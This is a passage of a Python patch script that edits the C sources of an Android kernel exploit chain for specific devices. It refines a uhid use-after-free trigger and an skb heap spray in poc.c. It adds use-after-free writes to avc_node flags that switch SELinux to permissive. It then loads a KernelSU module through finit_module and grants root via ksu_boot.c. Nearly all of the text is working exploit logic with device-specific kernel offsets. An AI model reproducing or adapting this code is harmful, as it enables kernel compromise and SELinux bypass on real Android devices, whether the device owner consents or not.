        "        struct {\n"
        "            uint64_t cand[8];\n"
        "            uint32_t ncand;\n"
        "            uint32_t open_ok;\n"
        "            uint32_t oerr;\n"
        "            uint32_t fsuid;\n"
        "            uint32_t pre_enf;\n"
        "            uint32_t post_enf;\n"
        "            uint32_t probe_ok;\n"
        "        } rb;\n"
    )
    if text.count(_p_struct_old) != 1:
        die("parent AVC struct anchor count=%d" %
            text.count(_p_struct_old))
    text = text.replace(_p_struct_old, _p_struct_new)

    _p_print_old = (
        "            printf(\"[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u \"\n"
        "                   \"post=%d candidates=%u\", round + 1, rb.pre_enf, rb.open_ok,\n"
        "                   rb.oerr, rb.fsuid, (int)rb.post_enf, rb.ncand);\n"
    )
    _p_print_new = (
        "            printf(\"[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u \"\n"
        "                   \"post=%d probe=%u candidates=%u\", round + 1,\n"
        "                   rb.pre_enf, rb.open_ok, rb.oerr, rb.fsuid,\n"
        "                   (int)rb.post_enf, rb.probe_ok, rb.ncand);\n"
    )
    if text.count(_p_print_old) != 1:
        die("parent AVC print anchor count=%d" %
            text.count(_p_print_old))
    text = text.replace(_p_print_old, _p_print_new)

    _p_check_old = (
        "            if (rb.post_enf != 1) {\n"
        "                printf(\"[-] avc: setenforce write was not denied \"\n"
        "                       \"(pre=%u post=%u); refusing to patch\\n\",\n"
        "                       rb.pre_enf, rb.post_enf);\n"
        "                b_rc = 2;\n"
        "                break;\n"
        "            }\n"
    )
    _p_check_new = (
        "            if (!rb.probe_ok) {\n"
        "                printf(\"[-] avc: kprobe verification unavailable or trace \"\n"
        "                       \"unverified; refusing to patch\\n\");\n"
        "                b_rc = 2;\n"
        "                break;\n"
        "            }\n"
        "            if (rb.pre_enf != 1 || rb.post_enf != 1) {\n"
        "                printf(\"[-] avc: setenforce write was not denied \"\n"
        "                       \"(pre=%u post=%u); refusing to patch\\n\",\n"
        "                       rb.pre_enf, rb.post_enf);\n"
        "                b_rc = 2;\n"
        "                break;\n"
        "            }\n"
    )
    _p_pre_old = (
        "            if (!rb.open_ok) {\n"
        "                if (direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0)\n"
        "                    fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
        "                spray_drain();\n"
        "                b_rc = 1;\n"
        "                break;\n"
        "            }\n"
    )
    _p_pre_new = (
        "            if (rb.pre_enf != 1) {\n"
        "                printf(\"[-] avc: enforce was not 1 before trigger \"\n"
        "                       \"(pre=%u post=%d); refusing to patch\\n\",\n"
        "                       rb.pre_enf, (int)rb.post_enf);\n"
        "                b_rc = 2;\n"
        "                break;\n"
        "            }\n"
        "            if (!rb.open_ok) {\n"
        "                if (direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms) < 0)\n"
        "                    fprintf(stderr, \"[-] avc: UAF write failed\\n\");\n"
        "                spray_drain();\n"
        "                b_rc = 1;\n"
        "                break;\n"
        "            }\n"
    )
    if text.count(_p_pre_old) != 1:
        die("parent AVC pre-enforce check anchor count=%d" %
            text.count(_p_pre_old))
    text = text.replace(_p_pre_old, _p_pre_new)

    if text.count(_p_check_old) != 1:
        die("parent AVC post-enforce check anchor count=%d" %
            text.count(_p_check_old))
    text = text.replace(_p_check_old, _p_check_new)

    _comment_old = (
        " *    denied write allocates a 72-byte struct avc_node; the tracefs kmem\n"
        " *    trace identifies it (kmem_cache_alloc return low21 0xaca00).  The\n"
        " *    switch word at node+28 sets AVD_FLAGS_PERMISSIVE (avd.flags bit 0),\n"
    )
    _comment_new = (
        " *    denied write allocates a 96-byte struct avc_node; kprobes verify\n"
        " *    the tclass=1/requested=128 decision and correlate the node returned\n"
        " *    by avc_alloc_node inside avc_insert, while kmem_cache_alloc low21\n"
        " *    0xc44e0 identifies that raw allocation.  The switch word at\n"
        " *    node+0x1c sets AVD_FLAGS_PERMISSIVE (ae.avd.flags bit 0),\n"
    )
    if text.count(_comment_old) != 1:
        die("top AVC comment anchor count=%d" % text.count(_comment_old))
    text = text.replace(_comment_old, _comment_new)

    _tr_comment_old = (
        "/* avc_alloc_node's kmem_cache_alloc returns at ...88aca00, so the\n"
        " * call-site low21 is 0xaca00.  A hit gives the freshly allocated\n"
        " * avc_node whose avd.allowed can then be patched. */\n"
    )
    _tr_comment_new = (
        "/* avc_alloc_node's kmem_cache_alloc call returns at ...88c44e0, so\n"
        " * the call-site low21 is 0xc44e0.  A hit gives the freshly allocated\n"
        " * avc_node whose ae.avd.flags byte is patched at node+0x1c. */\n"
    )
    if text.count(_tr_comment_old) != 1:
        die("trace AVC comment anchor count=%d" %
            text.count(_tr_comment_old))
    text = text.replace(_tr_comment_old, _tr_comment_new)

    # Keep the first credential/capability stage (steps 4-5) on the baseline
    # direct_uaf_write_ex() helper.  Only AVC stage writes (step 7 fsuid write,
    # node flag writes, and candidate key invalidations) use the
    # trace-confirmed avc_direct_uaf_write* helpers.
    for _old, _new, _want in [
        ("direct_uaf_write_syn(R + 0x1c",
         "avc_direct_uaf_write_syn(R + 0x1c", 2),
        ("direct_uaf_write_syn(avc_pending[k]",
         "avc_direct_uaf_write_syn(avc_pending[k]", 1),
        ("direct_uaf_write(rb.cand[ci] + 28",
         "avc_direct_uaf_write(rb.cand[ci] + 28", 4),
        ("direct_uaf_write_syn(rb.cand[k]",
         "avc_direct_uaf_write_syn(rb.cand[k]", 1),
    ]:
        _n = text.count(_old)
        if _n != _want:
            die("AVC verified call-site anchor %r count=%d want=%d" %
                (_old, _n, _want))
        text = text.replace(_old, _new)

    open(path, "w").write(text)

    # --- ksu_boot.c: garnet/diting defaults + pre-extracted libksud.so ---
    kp = os.path.join(DST, "ksu_boot.c")
    k = open(kp).read()
    kold = '#define KSU_SYMS_DEFAULT "/data/local/tmp/ko-syms-5.15.178.txt"'
    knew = '#define KSU_SYMS_DEFAULT "/data/local/tmp/ko-syms-5.10.246-garnet-diting.txt"'
    if k.count(kold) != 1:
        die("ksu_boot syms default not found")
    k = k.replace(kold, knew)

    kold = '#define KSU_KO_DEFAULT   "/data/local/tmp/ksu-a13.ko"'
    knew = '#define KSU_KO_DEFAULT   "/data/local/tmp/ksu-a12.ko"'
    if k.count(kold) != 1:
        die("ksu_boot ko default not found")
    k = k.replace(kold, knew)

    kold = '#define KSU_KSud         "/data/adb/ksud"'
    knew = (kold + '\n'
            '#define KSU_KSDSRC       "/data/local/tmp/libksud.so"')
    if k.count(kold) != 1:
        die("ksu_boot ksud define not found")
    k = k.replace(kold, knew)

    ksud_old = r'''    if (file_size(KSU_KSud) > 0) {
        (void)set_ksu_label(KSU_KSud);
        return 0;
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {'''
    ksud_new = r'''    if (file_size(KSU_KSud) > 0) {
        (void)set_ksu_label(KSU_KSud);
        return 0;
    }
    /* diting/garnet: run.sh and the app push the libksud.so matching the
     * selected manager so the userspace can be installed even when no
     * manager APK is present. */
    if (file_size(KSU_KSDSRC) > 0) {
        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\n", KSU_KSDSRC);
            return -1;
        }
        return set_ksu_label(KSU_KSud);
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {'''
    if k.count(ksud_old) != 1:
        die("ksu_boot ensure_ksud block not found")
    k = k.replace(ksud_old, ksud_new)

    # ksu_install_userspace: GRANT_ROOT first, then ksud install via su
    inst_old = r'''    printf("[ksu] stage: %s install\n", KSU_KSud);
    if (run_capture((char *const *)install, out, sizeof out, 60000) != 0) {
        printf("[!] ksu: install rc!=0: %s\n", out);
        fails++;
    }
    /* su_compat/shell_su_adb_only are not needed here: allow_shell=1
     * at load plus GRANT_ROOT already give adb shell a uid-0 su.  The
     * exec'd ksud only inherits cap_bset, so the ksuctl would fail with
     * EPERM anyway. */
    if (ksu_grant_root() != 0)
        printf("[!] ksu: GRANT_ROOT failed\n");
    return fails;'''
    inst_new = r'''    /* 1. GRANT_ROOT first — enables su in ksu domain. */
    if (ksu_grant_root() != 0)
        printf("[!] ksu: GRANT_ROOT failed\n");

    /* 2. Run ksud install or late-load depending on KSUD_MODE env. */
    {
        const char *ksud_mode = getenv("KSUD_MODE");
        int use_late = (ksud_mode && !strcmp(ksud_mode, "late-load"));

        if (use_late) {
            static const char *const late[] = {
                KSU_KSud, "late-load", "--kmi", "android12-5.10",
                "--allow-shell", NULL
            };
            printf("[ksu] stage: %s late-load\n", KSU_KSud);
            if (run_capture((char *const *)late, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: late-load rc!=0: %s\n", out);
                fails++;
            }
        } else {
            static const char *const inst[] = {
                KSU_KSud, "install", NULL
            };
            printf("[ksu] stage: %s install\n", KSU_KSud);
            if (run_capture((char *const *)inst, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: install rc!=0: %s\n", out);
                fails++;
            }
        }
    }
    return fails;'''
    if k.count(inst_old) != 1:
        die("ksu_boot install block not found")
    k = k.replace(inst_old, inst_new)

    # Dynamic manager package lookup: read /data/local/tmp/ksu-pkg.txt,
    # add KernelSU Next to the fallback list, and skip NULL entries.
    fma_old = """static int find_manager_apk(char *out, size_t cap)
{
    static const char *const pkgs[] = {
        "me.weishu.kernelsu", "com.derq31.kernelsu",
        "com.king.kernelsu",
    };
    DIR *app = opendir("/data/app");
    struct dirent *e;"""
    fma_new = """static int valid_pkg_name(const char *s)
{
    size_t n = strlen(s), label = 0;
    int dot = 0;

    if (n == 0 || n >= 128)
        return 0;
    for (size_t i = 0; i < n; i++) {
        unsigned char c = (unsigned char)s[i];

        if (c == '.') {
            if (label == 0)
                return 0;
            label = 0;
            dot = 1;
            continue;
        }
        if (label == 0) {
            if (!((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')))
                return 0;
        } else if (!((c >= 'a' && c <= 'z') ||
                     (c >= 'A' && c <= 'Z') ||
                     (c >= '0' && c <= '9') || c == '_')) {
            return 0;
        }
        label++;
    }
    return dot && label > 0;
}

static int read_manager_pkg(char *out, size_t cap)
{
    int f;
    struct stat st;
    ssize_t n;
    size_t len;

    if (cap < 2)
        return -1;
    f = open("/data/local/tmp/ksu-pkg.txt",
             O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
    if (f < 0)
        return -1;
    if (fstat(f, &st) != 0 || !S_ISREG(st.st_mode) ||
        st.st_size < 0 || st.st_size >= (off_t)cap) {
        close(f);
        return -1;
    }
    n = read(f, out, cap - 1);
    close(f);
    if (n <= 0)
        return -1;
    out[n] = 0;
    len = (size_t)n;
    while (len > 0 && (out[len - 1] == '\\n' ||
                       out[len - 1] == '\\r' ||
                       out[len - 1] == ' ' || out[len - 1] == '\\t'))
        out[--len] = 0;
    if (!valid_pkg_name(out)) {
        printf("[-] ksu: ignoring invalid ksu-pkg.txt value\\n");
        out[0] = 0;
        return -1;
    }
    return 0;
}

static int find_manager_apk(char *out, size_t cap)
{
    char dyn[128] = "";
    const char *pkgs[8];
    size_t npkgs = 0;
    DIR *app;
    struct dirent *e;

    if (read_manager_pkg(dyn, sizeof dyn) == 0 && dyn[0])
        pkgs[npkgs++] = dyn;
    pkgs[npkgs++] = "com.rifsxd.ksunext";
    pkgs[npkgs++] = "me.weishu.kernelsu";
    pkgs[npkgs++] = "com.derq31.kernelsu";
    pkgs[npkgs++] = "com.king.kernelsu";
    pkgs[npkgs++] = "com.resukisu.resukisu";
    pkgs[npkgs++] = "me.yuki.fina";
    pkgs[npkgs++] = "com.sukisu.nova";
    app = opendir("/data/app");"""
    if k.count(fma_old) != 1:
        die("ksu_boot find_manager_apk block not found")
    k = k.replace(fma_old, fma_new)

    fml_old = """            for (size_t i = 0; i < sizeof(pkgs) / sizeof(pkgs[0]); i++) {
                size_t n = strlen(pkgs[i]);
                char apk[600];

                if (strncmp(c->d_name, pkgs[i], n) != 0 ||"""
    fml_new = """            for (size_t i = 0; i < npkgs; i++) {
                size_t n;
                char apk[600];

                n = strlen(pkgs[i]);
                if (strncmp(c->d_name, pkgs[i], n) != 0 ||"""
    if k.count(fml_old) != 1:
        die("ksu_boot pkgs loop not found")
    k = k.replace(fml_old, fml_new)

    # ---- source-audit hardening in ksu_boot.c ---------------------------
    # Prefer the pushed libksud.so over a stale /data/adb/ksud, update the
    # comment, and try both installed lib directories.
    _s = k.index("/* Make /data/adb/ksud available")
    _e = k.index("/* Extract the android13-5.15 module", _s)
    _new = r'''/* Make /data/adb/ksud available and executable (ksu_file label). */
static int ensure_ksud(void)
{
    char apk[512] = "", lib[600];
    char *slash;

    /* diting/garnet: the app pushes the libksud.so matching the active
     * manager.  Refresh /data/adb/ksud from it first so switching managers
     * cannot load the new kernelsu.ko with a stale userspace. */
    if (file_size(KSU_KSDSRC) > 0) {
        if (copy_file(KSU_KSDSRC, KSU_KSud, 0755) != 0) {
            printf("[-] ksu: cannot copy %s\n", KSU_KSDSRC);
            return -1;
        }
        return set_ksu_label(KSU_KSud);
    }
    if (file_size(KSU_KSud) > 0) {
        if (set_ksu_label(KSU_KSud) != 0)
            return -1;
        return 0;
    }
    if (find_manager_apk(apk, sizeof apk) != 0) {
        printf("[-] ksu: no manager apk and no %s\n", KSU_KSud);
        return -1;
    }
    snprintf(lib, sizeof lib, "%s", apk);
    slash = strrchr(lib, '/');
    if (!slash)
        return -1;
    *slash = 0;
    {
        static const char *const rels[] = {
            "/lib/arm64/libksud.so",
            "/lib/arm64-v8a/libksud.so",
        };
        size_t blen = strlen(lib);
        int found = 0;

        for (size_t i = 0; i < sizeof(rels) / sizeof(rels[0]); i++) {
            size_t rlen = strlen(rels[i]);

            if (blen + rlen >= sizeof lib)
                continue;
            memcpy(lib + blen, rels[i], rlen + 1);
            if (access(lib, R_OK) == 0) {
                found = 1;
                break;
            }
        }
        if (!found) {
            printf("[-] ksu: libksud.so missing under %s\n", lib);
            return -1;
        }
    }
    if (copy_file(lib, KSU_KSud, 0755) != 0) {
        printf("[-] ksu: cannot copy %s\n", lib);
        return -1;
    }
    return set_ksu_label(KSU_KSud);
}

'''
    k = k[:_s] + _new + k[_e:]

    # Enforcing restore helper + checked ksu_load_module.
    _anchor = "/* finit_module the module the parent patched for this boot. */\n"
    if k.count(_anchor) != 1:
        die("ksu_boot load module anchor not found")
    _helper = r'''static int restore_enforcing(const char *where)
{
    if (write_text_file("/sys/fs/selinux/enforce", "1") != 0) {
        printf("[-] ksu: restore enforce write failed (%s) errno=%d\n",
               where, errno);
        return -1;
    }
    if (read_int_file("/sys/fs/selinux/enforce") != 1) {
        printf("[-] ksu: enforce is not 1 after restore (%s)\n", where);
        return -1;
    }
    return 0;
}

'''
    k = k.replace(_anchor, _helper + _anchor)

    _s = k.index("static int ksu_load_module(void)\n{")
    _e = k.index("static int ksu_grant_root(void)", _s)
    _new = r'''static int ksu_load_module(void)
{
    int fd;

    if (file_size(KSU_KO_PATCHED) <= 0) {
        printf("[-] ksu: %s missing\n", KSU_KO_PATCHED);
        return -1;
    }
    /* The parent patched the module while its fsuid still owned
     * /data/local/tmp; this process runs with fsuid 0 and cannot create
     * the temporary file there.  The permissive window is already open,
     * so the ksu_file label is not needed. */
    printf("[ksu] permissive: skipping ksu_file label\n");
    ksu_sync();
    fd = open(KSU_KO_PATCHED, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    errno = 0;
    {
        long rc = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
        int fe = errno;
        int enf_err;

        close(fd);
        /* Close the window immediately, before any logging or
         * userspace work. */
        enf_err = restore_enforcing("finit_module");
        printf("[ksu] finit_module=%ld errno=%d enforce=%d\n", rc, fe,
               read_int_file("/sys/fs/selinux/enforce"));
        ksu_sync();
        if (rc != 0 || enf_err != 0)
            return -1;
    }
    return 0;
}

'''
    k = k[:_s] + _new + k[_e:]

    # Checked userspace install: GRANT_ROOT failures count, mkdir/chmod/
    # unlink/symlink results are checked, and late-load KMI comes from uname.
    _s = k.index("/* Install the ksud userspace and enable shell su compatibility. */")
    _e = k.index("int ksu_boot_inline(unsigned long long slide", _s)
    _new = r'''/* Install the ksud userspace and enable shell su compatibility. */
static int ksu_install_userspace(void)
{
    char out[1024];
    char kmi[32] = "android12-5.10";
    char rel[128] = "";
    int fails = 0;

    if (mkdir("/data/adb/ksu", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/ksu/bin", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/ksu/bin failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (mkdir("/data/adb/modules", 0700) != 0 && errno != EEXIST) {
        printf("[!] ksu: mkdir /data/adb/modules failed: %s\n",
               strerror(errno));
        fails++;
    }
    if (ensure_ksud() != 0)
        return -1;
    if (chmod(KSU_KSud, 0755) != 0) {
        printf("[!] ksu: chmod %s failed: %s\n", KSU_KSud,
               strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/su") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (unlink("/data/adb/ksu/bin/ksud") != 0 && errno != ENOENT) {
        printf("[!] ksu: unlink ksud link failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/su") != 0) {
        printf("[!] ksu: symlink su failed: %s\n", strerror(errno));
        fails++;
    }
    if (symlink(KSU_KSud, "/data/adb/ksu/bin/ksud") != 0) {
        printf("[!] ksu: symlink ksud failed: %s\n", strerror(errno));
        fails++;
    }
    if (ksu_grant_root() != 0) {
        printf("[!] ksu: GRANT_ROOT failed\n");
        fails++;
    }

    kernel_release(rel, sizeof rel);
    {
        const char *ap = strstr(rel, "-android");
        const char *dot = strchr(rel, '.');

        if (ap && dot) {
            snprintf(kmi, sizeof kmi, "android%d-%d.%d", atoi(ap + 8),
                     atoi(rel), atoi(dot + 1));
        } else {
            printf("[!] ksu: cannot derive KMI from %s, using %s\n",
                   rel, kmi);
        }
    }

    {
        const char *ksud_mode = getenv("KSUD_MODE");
        int use_late = (ksud_mode && !strcmp(ksud_mode, "late-load"));

        if (use_late) {
            char *late[] = {
                (char *)KSU_KSud, (char *)"late-load", (char *)"--kmi",
                kmi, (char *)"--allow-shell", NULL
            };
            printf("[ksu] stage: %s late-load --kmi %s\n", KSU_KSud, kmi);
            if (run_capture(late, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: late-load rc!=0: %s\n", out);
                fails++;
            }
        } else {
            char *inst[] = {
                (char *)KSU_KSud, (char *)"install", NULL
            };
            printf("[ksu] stage: %s install\n", KSU_KSud);
            if (run_capture(inst, out, sizeof out, 60000) != 0) {
                printf("[!] ksu: install rc!=0: %s\n", out);
                fails++;
            }
        }
    }
    return fails;
}

'''
    k = k[:_s] + _new + k[_e:]

    _s = k.index("int ksu_boot_inline(unsigned long long slide")
    _new = r'''int ksu_boot_inline(unsigned long long slide, const char *syms_path)
{
    int fails;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (!syms_path || !*syms_path)
        syms_path = KSU_SYMS_DEFAULT;
    printf("[ksu] inline uid=%u euid=%u slide=%#llx syms=%s enforce=%d\n",
           (unsigned)getuid(), (unsigned)geteuid(), slide, syms_path,
           read_int_file("/sys/fs/selinux/enforce"));
    ksu_sync();
    if (!module_live()) {
        if (ksu_load_module() != 0 || !module_live()) {
            printf("[-] ksu: module load failed\n");
            (void)restore_enforcing("load-failed");
            printf("[ksu] enforcing restored: %d\n",
                   read_int_file("/sys/fs/selinux/enforce"));
            return -1;
        }
        if (restore_enforcing("after finit_module") != 0)
            return -1;
        /* The permissive window only has to cover finit_module; the
         * remaining steps are kernel ioctls plus the ksu domain. */
        printf("[ksu] enforcing restored after finit_module: %d\n",
               read_int_file("/sys/fs/selinux/enforce"));
    } else {
        printf("[ksu] kernelsu already live, skipping finit_module\n");
        if (restore_enforcing("already-live") != 0)
            return -1;
    }
    printf("[ksu] module live\n");
    fails = ksu_install_userspace();
    if (restore_enforcing("userspace") != 0)
        return -1;
    printf("[ksu] userspace failures=%d module=%d enforce=%d\n", fails,
           module_live(), read_int_file("/sys/fs/selinux/enforce"));
    return fails == 0 ? 0 : -1;
}
'''
    k = k[:_s] + _new

    open(kp, "w").write(k)

    # --- poc.c: same-CPU spray distribution, validation, error checks ---
    pp = os.path.join(DST, "poc.c")
    p = open(pp).read()

    _old = """\tif (cpu >= 0) {
\t\tCPU_ZERO(&set);
\t\tCPU_SET(cpu, &set);
\t\tif (sched_setaffinity(0, sizeof(set), &set) < 0) {
\t\t\tperror("sched_setaffinity");
\t\t\treturn -1;
\t\t}
\t}"""
    _new = """\tif (cpu < -1 || cpu >= CPU_SETSIZE) {
\t\tfprintf(stderr, "invalid cpu %d\\n", cpu);
\t\treturn -1;
\t}
\tif (cpu >= 0) {
\t\tCPU_ZERO(&set);
\t\tCPU_SET(cpu, &set);
\t\tif (sched_setaffinity(0, sizeof(set), &set) < 0) {
\t\t\tperror("sched_setaffinity");
\t\t\treturn -1;
\t\t}
\t}"""
    if p.count(_old) != 1:
        die("poc spray_setup cpu block not found")
    p = p.replace(_old, _new)

    _old = """static int spray_fire(int n, const unsigned char *buf, int payload_mode) {
\tcpu_set_t saved, one;
\tlong per_cpu;

\tbuild_payload((unsigned char *)buf, SPRAY_LEN, payload_mode);

\tif (sched_getaffinity(0, sizeof(saved), &saved) < 0)
\t\treturn -1;
\tif (n >= 8) {
\t\tper_cpu = n / 8;
\t\tfor (int c = 0; c < 8; c++) {
\t\t\tif (!CPU_ISSET(c, &saved))
\t\t\t\tcontinue;
\t\t\tCPU_ZERO(&one);
\t\t\tCPU_SET(c, &one);
\t\t\tsched_setaffinity(0, sizeof(one), &one);
\t\t\tfor (long i = 0; i < per_cpu; i++) {
\t\t\t\tint p = (int)(i % SPRAY_PAIRS);
\t\t\t\tif (write(spray_fd[p][0], buf, SPRAY_LEN) !=
\t\t\t\t    (ssize_t)SPRAY_LEN) {
\t\t\t\t\tperror("spray write");
\t\t\t\t\treturn -1;
\t\t\t\t}
\t\t\t}
\t\t}
\t\tsched_setaffinity(0, sizeof(saved), &saved);
\t} else {
\t\tfor (long i = 0; i < n; i++) {
\t\t\tint p = (int)(i % SPRAY_PAIRS);
\t\t\tif (write(spray_fd[p][0], buf, SPRAY_LEN) !=
\t\t\t    (ssize_t)SPRAY_LEN) {
\t\t\t\tperror("spray write");
\t\t\t\treturn -1;
\t\t\t}
\t\t}
\t}
\treturn 0;
}"""
    _new = """static int spray_fire(int n, const unsigned char *buf, int payload_mode) {
\tcpu_set_t saved, one;
\tint avail = 0, idx = 0;
\tlong per_cpu, extra;

\tbuild_payload((unsigned char *)buf, SPRAY_LEN, payload_mode);

\tif (n <= 0)
\t\treturn 0;
\tif (sched_getaffinity(0, sizeof(saved), &saved) < 0)
\t\treturn -1;
\tfor (int c = 0; c < CPU_SETSIZE; c++)
\t\tif (CPU_ISSET(c, &saved))
\t\t\tavail++;
\tif (avail <= 0)
\t\treturn -1;
\tper_cpu = n / avail;
\textra = n % avail;
\tfor (int c = 0; c < CPU_SETSIZE; c++) {
\t\tlong count;

\t\tif (!CPU_ISSET(c, &saved))
\t\t\tcontinue;
\t\tcount = per_cpu + (idx++ < extra ? 1 : 0);
\t\tCPU_ZERO(&one);
\t\tCPU_SET(c, &one);
\t\tif (sched_setaffinity(0, sizeof(one), &one) < 0) {
\t\t\tperror("sched_setaffinity");
\t\t\tsched_setaffinity(0, sizeof(saved), &saved);
\t\t\treturn -1;
\t\t}
\t\tfor (long i = 0; i < count; i++) {
\t\t\tint sp = (int)(i % SPRAY_PAIRS);
\t\t\tif (write(spray_fd[sp][0], buf, SPRAY_LEN) !=
\t\t\t    (ssize_t)SPRAY_LEN) {
\t\t\t\tperror("spray write");
\t\t\t\tsched_setaffinity(0, sizeof(saved), &saved);
\t\t\t\treturn -1;
\t\t\t}
\t\t}
\t}
\tsched_setaffinity(0, sizeof(saved), &saved);
\treturn 0;
}"""
    if p.count(_old) != 1:
        die("poc spray_fire block not found")
    p = p.replace(_old, _new)

    # poc: reject bad --cpu values.
    _old = """\t\t} else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) {
\t\t\tcpu = atoi(argv[++i]);"""
    _new = """\t\t} else if (!strcmp(argv[i], "--cpu") && i + 1 < argc) {
\t\t\tchar *end = NULL;
\t\t\tlong v;
\t\t\terrno = 0;
\t\t\tv = strtol(argv[++i], &end, 10);
\t\t\tif (errno || !end || *end || v < -1 || v >= CPU_SETSIZE) {
\t\t\t\tfprintf(stderr, "invalid --cpu value\\n");
\t\t\t\treturn 2;
\t\t\t}
\t\t\tcpu = (int)v;"""
    if p.count(_old) != 1:
        die("poc cpu option block not found")
    p = p.replace(_old, _new)

    # poc: close fds on all early exits and check pump/spray results.
    _old = """\tif (spray_n > 0 && spray_setup(cpu, &spray_buf) < 0)
\t\treturn 1;

\tint fd_t = uhid_open();
\tif (fd_t < 0)
\t\treturn 1;
\tint fd_p = uhid_open();
\tif (fd_p < 0)
\t\treturn 1;

\tlong t0 = now_ms();
\tif (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101,
\t\t\trdesc_touch, sizeof(rdesc_touch)) < 0)
\t\treturn 1;
\tif (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102,
\t\t\trdesc_pad, sizeof(rdesc_pad)) < 0)
\t\treturn 1;
\tprintf("[*] created touch(pid=0x1101) + pad(pid=0x1102), same phys\\n");

\tif (!probe_only) {
\t\tpump_until_start(fd_t, t0 + 1000);
\t\tpump_until_start(fd_p, t0 + 1000);
\t\tprintf("[*] both devices probed\\n");
\t}"""
    _new = """\tif (spray_n > 0 && spray_setup(cpu, &spray_buf) < 0)
\t\treturn 1;

\tint rc = 1;
\tint fd_t = -1, fd_p = -1;
\tint touch_created = 0, pad_created = 0;
\tlong t0 = now_ms();
\tfd_t = uhid_open();
\tif (fd_t < 0)
\t\tgoto out;
\tfd_p = uhid_open();
\tif (fd_p < 0)
\t\tgoto out;
\tif (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101,
\t\t\trdesc_touch, sizeof(rdesc_touch)) < 0)
\t\tgoto out;
\ttouch_created = 1;
\tif (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102,
\t\t\trdesc_pad, sizeof(rdesc_pad)) < 0)
\t\tgoto out;
\tpad_created = 1;
\tprintf("[*] created touch(pid=0x1101) + pad(pid=0x1102), same phys\\n");

\tif (!probe_only) {
\t\tint p1 = pump_until_start(fd_t, t0 + 1000);
\t\tint p2 = pump_until_start(fd_p, t0 + 1000);
\t\tif (p1 < 0 || p2 < 0) {
\t\t\tfprintf(stderr, "[-] probe pump failed\\n");
\t\t\tgoto out;
\t\t}
\t\tif (!p1 || !p2)
\t\t\tfprintf(stderr, "[!] probe START not seen before timeout\\n");
\t\tprintf("[*] both devices probed\\n");
\t}"""
    if p.count(_old) != 1:
        die("poc main setup block not found")
    p = p.replace(_old, _new)

    _old = """\tif (destroy_only || probe_only) {
\t\tprintf("[*] probe/destroy-only mode: nothing triggered\\n");
\t\tuhid_destroy(fd_t);
\t\tuhid_destroy(fd_p);
\t\treturn 0;
\t}"""
    _new = """\tif (destroy_only || probe_only) {
\t\tprintf("[*] probe/destroy-only mode: nothing triggered\\n");
\t\trc = 0;
\t\tgoto out;
\t}"""
    if p.count(_old) != 1:
        die("poc probe_only block not found")
    p = p.replace(_old, _new)

    _old = """\tprintf("[*] destroying touch side (frees its input_dev)\\n");
\tuhid_destroy(fd_t);"""
    _new = """\tprintf("[*] destroying touch side (frees its input_dev)\\n");
\tuhid_destroy(fd_t);
\ttouch_created = 0;"""
    if p.count(_old) != 1:
        die("poc destroy touch block not found")
    p = p.replace(_old, _new)

    _old = """\t\tif (spread_ms > 0) {
\t\t\tprintf("[*] spreading %ld skbs over %ldms (payload=%d)\\n",
\t\t\t\tspray_n, spread_ms, payload_mode);
\t\t\tspray_spread(spray_n, spread_ms, spray_buf,
\t\t\t\t     payload_mode);
\t\t} else {
\t\t\tprintf("[*] spraying %ld x %luB skbs (payload=%d)\\n",
\t\t\t\tspray_n, SPRAY_LEN, payload_mode);
\t\t\tspray_fire(spray_n, spray_buf, payload_mode);
\t\t}"""
    _new = """\t\tif (spread_ms > 0) {
\t\t\tprintf("[*] spreading %ld skbs over %ldms (payload=%d)\\n",
\t\t\t\tspray_n, spread_ms, payload_mode);
\t\t\tif (spray_spread(spray_n, spread_ms, spray_buf,
\t\t\t\t\t payload_mode) < 0) {
\t\t\t\tfprintf(stderr, "[-] spray failed\\n");
\t\t\t\tgoto out;
\t\t\t}
\t\t} else {
\t\t\tprintf("[*] spraying %ld x %luB skbs (payload=%d)\\n",
\t\t\t\tspray_n, SPRAY_LEN, payload_mode);
\t\t\tif (spray_fire(spray_n, spray_buf, payload_mode) < 0) {
\t\t\t\tfprintf(stderr, "[-] spray failed\\n");
\t\t\t\tgoto out;
\t\t\t}
\t\t}"""
    if p.count(_old) != 1:
        die("poc spray dispatch block not found")
    p = p.replace(_old, _new)

    _old = """\tlong dl = now_ms() + 300;
\tpump_until_start(fd_p, dl); /* drain events briefly */

\tuhid_destroy(fd_p);
\tspray_release();
\tprintf("[+] sequence complete\\n");
\treturn 0;
}"""
    _new = """\tlong dl = now_ms() + 300;
\tint pr = pump_until_start(fd_p, dl); /* drain events briefly */
\tif (pr < 0)
\t\tfprintf(stderr, "[!] final pump failed\\n");

\tuhid_destroy(fd_p);
\tpad_created = 0;
\tprintf("[+] sequence complete\\n");
\trc = 0;
out:
\tif (pad_created)
\t\tuhid_destroy(fd_p);
\tif (touch_created)
